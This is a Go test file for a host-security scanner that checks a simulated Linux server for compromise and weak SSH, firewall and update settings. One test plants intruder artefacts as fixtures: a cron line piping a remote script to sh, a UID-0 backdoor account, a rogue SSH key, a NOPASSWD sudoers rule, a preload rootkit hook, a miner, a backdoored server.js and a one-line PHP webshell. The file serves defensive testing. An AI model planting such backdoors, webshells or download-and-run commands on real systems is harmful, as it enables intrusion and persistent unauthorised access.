package hostsec

import (
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"
)

const (
	opKey    = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl operator@laptop"
	evilKey  = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBRjYmQ6Zm9vYmFyYmF6cXV4cXV1eHh4eHh4eHh4eHh4eHh4 backdoor"
	passwdOK = "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nnextdeploy:x:999:999::/opt/nextdeploy:/usr/sbin/nologin\n" // #nosec G101 -- /etc/passwd fixture, no secrets
)

type fakeBox struct {
	t    *testing.T
	root string
	cmds map[string]string // "name args" prefix -> output.
	fail map[string]bool
}

func newBox(t *testing.T) *fakeBox {
	b := &fakeBox{t: t, root: t.TempDir(), cmds: map[string]string{}, fail: map[string]bool{}}
	b.write("/etc/hostname", "web-1\n")
	b.write("/etc/passwd", passwdOK)
	b.write("/root/.ssh/authorized_keys", opKey+"\n")
	b.write("/etc/sudoers", "root ALL=(ALL:ALL) ALL\n")
	b.write("/etc/cron.d/nextdeploy-geoip", "17 4 4 * * root nextdeployd geoip update\n")
	b.write("/proc/uptime", "100000.00 1.00\n")
	b.cmds["sshd -T"] = "port 22\npasswordauthentication no\npermitrootlogin without-password\n"
	b.cmds["ufw status"] = "Status: active\n"
	b.cmds["ss -H -tulpn"] = strings.Join([]string{
		`tcp   LISTEN 0 4096 0.0.0.0:22      0.0.0.0:* users:(("sshd",pid=800,fd=3))`,
		`tcp   LISTEN 0 4096 *:443           *:*       users:(("caddy",pid=900,fd=7))`,
		`tcp   LISTEN 0 511  *:3000          *:*       users:(("node",pid=1200,fd=20))`,
		`tcp   LISTEN 0 4096 127.0.0.1:2019  0.0.0.0:* users:(("caddy",pid=900,fd=3))`,
		`udp   UNCONN 0 0    127.0.0.53%lo:53 0.0.0.0:* users:(("systemd-resolve",pid=500,fd=13))`,
	}, "\n")
	b.cmds["systemctl list-unit-files"] = "ssh.service enabled enabled\ncaddy.service enabled enabled\nnextdeploy@web.service enabled enabled\n"
	b.cmds["systemctl is-active --quiet fail2ban"] = ""
	b.cmds["fail2ban-client status"] = "Status\n|- Number of jail: 1\n`- Jail list: caddy\n"
	b.cmds["fail2ban-client status caddy"] = "`- Actions\n   |- Currently banned: 3\n"
	b.cmds["journalctl"] = "2026-12-01T10:00:00+0000 web-1 sshd[1]: Accepted publickey for root from 81.2.69.142 port 5000 ssh2: ED25519 SHA256:x\n"
	b.write("/etc/apt/apt.conf.d/20auto-upgrades", `APT::Periodic::Unattended-Upgrade "1";`)
	b.process(800, "sshd", "/usr/sbin/sshd", 0)
	b.process(1200, "node", "/usr/bin/node", 95) // busy app: known, not flagged.
	b.release("web", "1700000000-abc", map[string]string{
		"server.js":                        "require('next')",
		".next/server/app/page.js":         "export default 1",
		".next/server/app/index.html":      "<html>v1</html>",
		"public/logo.svg":                  "<svg/>",
		"node_modules/next/dist/server.js": "module.exports={}",
		".env.nextdeploy":                  "SECRET=1",
	})

	return b
}

func (b *fakeBox) write(p, content string) {
	full := filepath.Join(b.root, p)
	err := os.MkdirAll(filepath.Dir(full), 0o750)
	if err != nil {
		b.t.Fatal(err)
	}

	err = os.WriteFile(full, []byte(content), 0o600)
	if err != nil {
		b.t.Fatal(err)
	}
}

func (b *fakeBox) process(pid int, comm, exe string, cpuPct float64) {
	dir := filepath.Join(b.root, "proc", itoa(pid))

	_ = os.MkdirAll(dir, 0o750)
	err := os.Symlink(exe, filepath.Join(dir, "exe"))
	if err != nil {
		b.t.Fatal(err)
	}

	_ = os.WriteFile(filepath.Join(dir, "comm"), []byte(comm+"\n"), 0o600)
	// started at uptime 10000s (100Hz ticks); ran cpuPct of the 90000s since.
	ticks := int(cpuPct / 100 * 90000 * 100)
	stat := "1 (" + comm + ") S" + strings.Repeat(" 0", 10) + " " + itoa(ticks) + " 0" + strings.Repeat(" 0", 6) + " 1000000 0 0"
	_ = os.WriteFile(filepath.Join(dir, "stat"), []byte(stat), 0o600)
}

func itoa(n int) string { return strconv.Itoa(n) }

func (b *fakeBox) release(app, id string, files map[string]string) {
	rel := filepath.Join(DefaultAppsDir, app, "releases", id)
	for p, c := range files {
		b.write(filepath.Join(rel, p), c)
	}

	cur := filepath.Join(b.root, DefaultAppsDir, app, "current")

	_ = os.Remove(cur)
	err := os.Symlink(filepath.Join(b.root, rel), cur)
	if err != nil {
		b.t.Fatal(err)
	}

	err = WriteReleaseManifest(filepath.Join(b.root, DefaultIntegrityDir), filepath.Join(b.root, DefaultAppsDir), app, id, filepath.Join(b.root, rel))
	if err != nil {
		b.t.Fatal(err)
	}
}

func (b *fakeBox) sys() System {
	return System{
		Root: b.root,
		Run: func(name string, args ...string) (string, error) {
			full := strings.TrimSpace(name + " " + strings.Join(args, " "))

			best := ""
			for k := range b.cmds {
				if strings.HasPrefix(full, k) && len(k) > len(best) {
					best = k
				}
			}

			if best == "" || b.fail[best] {
				return "", os.ErrNotExist
			}

			return b.cmds[best], nil
		},
		Country: func(ip string) string {
			if ip == "81.2.69.142" {
				return "GB"
			}

			return ""
		},
		Now: func() time.Time { return time.Date(2026, 12, 2, 12, 0, 0, 0, time.UTC) },
	}
}

func (b *fakeBox) check(base *Baseline) *Report {
	opts := Options{IntegrityDir: DefaultIntegrityDir, AppsDir: DefaultAppsDir}
	if base != nil {
		opts.Baseline, opts.HasBaseline = *base, true
	}
	// integrity paths are host paths; checkIntegrity prefixes Root itself.
	return Run(b.sys(), &opts)
}

func findings(r *Report, sev Severity, check string) []Finding {
	var out []Finding

	for _, f := range r.Findings {
		if f.Severity == sev && (check == "" || f.Check == check) {
			out = append(out, f)
		}
	}

	return out
}

func TestCleanHardenedServer(t *testing.T) {
	b := newBox(t)
	base := CollectBaseline(b.sys())

	r := b.check(&base)
	if r.Counts[Critical]+r.Counts[High] != 0 {
		var buf strings.Builder
		Format(&buf, r, false)
		t.Fatalf("clean server flagged:\n%s", buf.String())
	}

	if r.Verdict != "no-signs-found" || r.ExitCode() != 0 {
		t.Errorf("verdict=%s exit=%d", r.Verdict, r.ExitCode())
	}

	if len(findings(r, OK, "integrity")) != 1 {
		t.Errorf("release integrity should pass: %+v", r.Findings)
	}
}

func TestCompromisedServer(t *testing.T) {
	b := newBox(t)
	base := CollectBaseline(b.sys())

	// What an intruder typically leaves behind:.
	b.write("/etc/passwd", passwdOK+"sysadm:x:0:0::/root:/bin/bash\n")            // UID-0 backdoor account.
	b.write("/root/.ssh/authorized_keys", opKey+"\n"+evilKey+"\n")                // persistence key.
	b.write("/etc/cron.d/.update", "* * * * * root curl -s http://x/y.sh | sh\n") // cron persistence.
	b.write("/etc/ld.so.preload", "/usr/lib/libprocesshider.so\n")                // rootkit hook.
	b.write("/etc/sudoers.d/90-sysadm", "sysadm ALL=(ALL) NOPASSWD:ALL\n")        // sudo backdoor.
	b.cmds["systemctl list-unit-files"] += "kworkerd.service enabled enabled\n"   // boot persistence.
	b.cmds["ss -H -tulpn"] += "\n" + `tcp LISTEN 0 128 0.0.0.0:4444 0.0.0.0:* users:(("kworkerd",pid=6666,fd=3))`
	b.process(6666, "kworkerd", "/tmp/.x/kworkerd", 0)   // payload in /tmp.
	b.process(7777, "xmrig", "/usr/local/bin/xmrig", 99) // miner.

	var journal strings.Builder
	for range 30 {
		journal.WriteString("2026-12-01T09:00:00+0000 web-1 sshd[2]: Failed password for root from 45.9.20.1 port 1 ssh2\n")
	}

	journal.WriteString("2026-12-01T09:05:00+0000 web-1 sshd[3]: Accepted password for root from 45.9.20.1 port 2 ssh2\n")
	b.cmds["journalctl"] += journal.String()
	rel := filepath.Join(DefaultAppsDir, "web", "releases", "1700000000-abc")
	b.write(filepath.Join(rel, "server.js"), "require('next');require('child_process').exec(process.env.X)") // backdoored app.
	b.write(filepath.Join(rel, "public", "shell.php"), "<?php system($_GET['c']);")                          // webshell.
	b.write(filepath.Join(rel, ".next", "server", "app", "index.html"), "<html>v2 via ISR</html>")           // legit ISR write.

	r := b.check(&base)

	want := map[string]Severity{
		"accounts": Critical, "processes": Critical, "logins": Critical, "integrity": Critical,
		"ssh-keys": High, "cron": High, "services": High, "sudoers": High, "listeners": Medium,
	}
	for check, sev := range want {
		if len(findings(r, sev, check)) == 0 {
			var buf strings.Builder
			Format(&buf, r, false)
			t.Errorf("expected a %s %s finding:\n%s", sev, check, buf.String())
		}
	}

	if d := strings.Join(findings(r, High, "sudoers")[0].Detail, ","); d != "/etc/sudoers.d/90-sysadm (new)" {
		t.Errorf("sudoers detail = %s", d)
	}

	integ := findings(r, Critical, "integrity")[0]

	joined := strings.Join(integ.Detail, "\n")
	if !strings.Contains(joined, "modified: server.js") || !strings.Contains(joined, "added:    public/shell.php") {
		t.Errorf("integrity detail = %v", integ.Detail)
	}

	if strings.Contains(joined, "index.html") {
		t.Errorf("ISR output must not count as tampering: %v", integ.Detail)
	}

	procs := strings.Join(findings(r, Critical, "processes")[0].Detail, "\n") + strings.Join(findings(r, Critical, "processes")[1].Detail, "\n")
	if !strings.Contains(procs, "xmrig") || !strings.Contains(procs, "/tmp/.x/kworkerd") {
		t.Errorf("process findings = %s", procs)
	}

	if r.Verdict != "possible-compromise" || r.ExitCode() != 3 {
		t.Errorf("verdict=%s exit=%d", r.Verdict, r.ExitCode())
	}
}

func TestWeakPostureWithoutBaseline(t *testing.T) {
	b := newBox(t)
	b.cmds["sshd -T"] = "port 22\npasswordauthentication yes\npermitrootlogin yes\n"
	b.fail["ufw status"] = true
	delete(b.cmds, "systemctl is-active --quiet fail2ban")
	b.write("/etc/apt/apt.conf.d/20auto-upgrades", "")

	r := b.check(nil)
	if len(findings(r, High, "ssh")) != 2 || len(findings(r, High, "firewall")) != 1 {
		t.Errorf("ssh/firewall findings wrong: %+v", r.Findings)
	}
	// No firewall: the publicly bound Node port is a real exposure.
	if len(findings(r, High, "listeners")) != 1 {
		t.Errorf("exposed node port should be high without a firewall: %+v", findings(r, "", "listeners"))
	}

	if len(findings(r, Medium, "updates")) != 1 || len(findings(r, Medium, "fail2ban")) != 1 {
		t.Errorf("updates/fail2ban findings missing")
	}

	if r.Verdict != "at-risk" || r.ExitCode() != 2 {
		t.Errorf("verdict=%s exit=%d", r.Verdict, r.ExitCode())
	}
}

func TestUnknownCPUHogIsFlaggedButBusyAppIsNot(t *testing.T) {
	b := newBox(t)
	b.process(4242, "systemd-helper", "/usr/lib/systemd-helper", 97)
	r := b.check(nil)

	hogs := findings(r, Medium, "processes")
	if len(hogs) != 1 || !strings.Contains(strings.Join(hogs[0].Detail, ""), "systemd-helper") {
		t.Fatalf("hog findings = %+v", hogs)
	}

	if strings.Contains(strings.Join(hogs[0].Detail, ""), "node") {
		t.Errorf("the app's own node process must not be flagged as a hog")
	}
}

func TestLoginsAnnotatedWithCountry(t *testing.T) {
	b := newBox(t)
	r := b.check(nil)

	info := findings(r, Info, "logins")
	if len(info) == 0 || !strings.Contains(info[0].Detail[0], "81.2.69.142 [GB] via publickey") {
		t.Errorf("logins = %+v", info)
	}
}

func TestKeyFingerprintMatchesSSHKeygen(t *testing.T) {
	bin, err := exec.LookPath("ssh-keygen")
	if err != nil {
		t.Skip("ssh-keygen not installed")
	}

	f := filepath.Join(t.TempDir(), "k.pub")
	_ = os.WriteFile(f, []byte(opKey+"\n"), 0o600)

	out, err := exec.CommandContext(t.Context(), bin, "-lf", f).Output() // #nosec G204 -- ssh-keygen from PATH on a temp fixture
	if err != nil {
		t.Skip("ssh-keygen could not parse the fixture key")
	}

	want := strings.Fields(string(out))[1]
	if got := keyFingerprint(opKey); !strings.HasPrefix(got, want+" ") {
		t.Errorf("fingerprint %q, ssh-keygen says %q", got, want)
	}

	if got := keyFingerprint(`command="/bin/true",no-pty ` + opKey); !strings.HasPrefix(got, want) {
		t.Errorf("options prefix not handled: %q", got)
	}
}

func TestBaselineRoundTrip(t *testing.T) {
	b := newBox(t)

	p := filepath.Join(t.TempDir(), "sec", "baseline.json")
	if _, ok, err := LoadBaseline(p); ok || err != nil {
		t.Fatalf("missing baseline: ok=%v err=%v", ok, err)
	}

	base := CollectBaseline(b.sys())
	if err := SaveBaseline(p, &base); err != nil {
		t.Fatal(err)
	}

	got, ok, err := LoadBaseline(p)
	if err != nil || !ok || len(got.SSHKeys["root"]) != 1 || len(got.Services) != 2 {
		t.Fatalf("round trip: %+v ok=%v err=%v", got, ok, err)
	}

	if info, _ := os.Stat(p); info.Mode().Perm() != 0o600 {
		t.Errorf("baseline must be root-only, got %v", info.Mode().Perm())
	}
}
